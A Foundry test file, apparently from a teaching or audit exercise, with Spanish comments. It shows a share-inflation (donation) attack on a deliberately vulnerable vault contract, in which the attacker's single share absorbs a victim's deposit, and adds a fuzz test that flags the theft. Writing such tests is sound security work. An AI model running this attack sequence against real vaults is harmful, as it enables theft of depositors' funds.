// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";
import "../src/VaultFloatingVulnerable.sol";


contract VaultFloatingVulnerableTest is Test {
    VaultFloatingVulnerable vault;
    address victima = makeAddr("victima");
    address atacante = makeAddr("atacante");

    function setUp() public {
        vault = new VaultFloatingVulnerable();
        vm.deal(victima, 10 ether);
        vm.deal(atacante, 10 ether+1000);
    }

    function test_Atacante_RobaLaVault_conFloatingPointError() public {
        //El atacante deposita 1000 wei y recibe 1 shares
        vm.prank(atacante);
        vault.deposit{value: 1000}();

        //El atacante inyecta dinero sin usar deposit

        vm.prank(atacante);
        (bool ok, ) = address(vault).call{value: 10 ether}("");
        require(ok);

        //Una victima deposita plata y no recibe shares
        vm.prank(victima);
        vault.deposit{value: 10 ether}();


        //El atacante retira su unica share, la cual absorbio el dinero de la victima
        vm.prank(atacante);
        vault.withdraw(1);

        assertEq(vault.shares(victima),0);
        assertEq(address(vault).balance,0 ether);
        assertLe(address(atacante).balance,10 ether+1000, "El atacante robo dinero");
    }

    function test_Fuzz_Atacante_RobaLaVault_conFloatingPointError(uint256 donacionAtacante, uint256 depositoVictima) public {

    //Acotamos los posibles valores que genera el fuzzTest
    depositoVictima = bound(depositoVictima, 1 ether, 100 ether);
    donacionAtacante = bound(donacionAtacante, depositoVictima, 500 ether);
    uint256 capitalAtacante = 1000 + donacionAtacante;
    vm.deal(atacante, capitalAtacante);
    vm.deal(victima, depositoVictima);

    // Mantenemos los 1000 wei
    vm.prank(atacante);
    vault.deposit{value: 1000}();

    // El atacante inyecta la donación aleatoria
    vm.prank(atacante);
    (bool ok, ) = address(vault).call{value: donacionAtacante}("");
    require(ok);

    // La víctima deposita su monto aleatorio y recibe 0 shares
    vm.prank(victima);
    vault.deposit{value: depositoVictima}();

    // El atacante retira su 1 share y se lleva todo el dinero
    vm.prank(atacante);
    vault.withdraw(1);
    // El atacante nunca debería terminar con más dinero del que invirtió.
    assertLe(address(atacante).balance, capitalAtacante, "Vulnerabilidad detectada: el atacante robo fondos");
}
}